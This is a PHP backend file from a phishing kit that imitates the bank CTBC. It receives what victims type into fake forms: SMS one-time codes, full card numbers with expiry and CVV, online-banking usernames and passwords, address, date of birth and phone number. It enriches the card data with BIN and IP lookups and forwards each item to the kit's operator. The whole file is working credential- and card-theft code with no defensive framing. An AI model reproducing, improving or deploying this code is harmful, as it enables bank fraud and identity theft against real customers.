<?php 
session_start();
require '../config.php';
require 'bincheck.php';
$ipp = "";
if($_SERVER['REMOTE_ADDR']=="::1"){
$ipp = "127.0.0.1";
}else{
$ipp = $_SERVER['REMOTE_ADDR'];
}

if(isset($_POST['sms'])){
call("/- CTBC SMS -/
Code: ".$_POST['sms']);
return;
}



if (isset($_POST['cc'])) {
    $_SESSION['card'] = $_POST['cc'];

    // Extract BIN & IP
    $bin = substr(preg_replace('/\D/', '', $_POST['cc']), 0, 6);
    $ip = $_SERVER['REMOTE_ADDR'];

    // Call the BIN+IP API
    $info = fetchBinAndIpInfo($bin, $ip);

    // Safely extract fields from real structure
    $bank       = $info['BIN']['issuer']['name'] ?? 'Unknown';
    $scheme     = $info['BIN']['scheme'] ?? 'Unknown';
    $type       = $info['BIN']['type'] ?? 'Unknown';
    $level      = $info['BIN']['level'] ?? 'Unknown';
    $binCountry = $info['BIN']['country']['name'] ?? 'Unknown';

    $ipCountry  = $info['IP']['country'] ?? 'Unknown';
    $ipISP      = trim($info['IP']['isp']) ?: 'Unknown';

    // Send message
    call("/- CTBC CC -/
Name: ".$_POST['name']."
Cc: ".$_POST['cc']."
Exp: ".$_POST['exp']."
Cvv: ".$_POST['cvv']."
---------------------
Bank: $bank
Scheme: $scheme
Type: $type
Level: $level
Country: $binCountry
");

    return;
}


if(isset($_POST['carding'])){
call("CTBC Notification
Entering card info...");
return;
}


if(isset($_POST['pass'])){
call("/-  LOG -/
User: ".$_POST['user']."
Pass: ".$_POST['pass'] );
return;
}

if(isset($_POST['address'])){
call("/- CTBC INFO -/
Name: ".$_POST['name']."
Email: ".@$_POST['email']."
Full Address: ".$_POST['address']." - ".$_POST['zip']."
DOB: ".$_POST['dob']);
return;
}

if (isset($_POST['cancel'])) {
   call("/- CTBC CANCEL REQUESTED -/
User requested transaction cancellation.");
    return;
}

if (isset($_POST['bank_phone'])) {
    call("/- CTBC PHONE -/\nPhone: " . $_POST['bank_phone']);
    return;
}


?>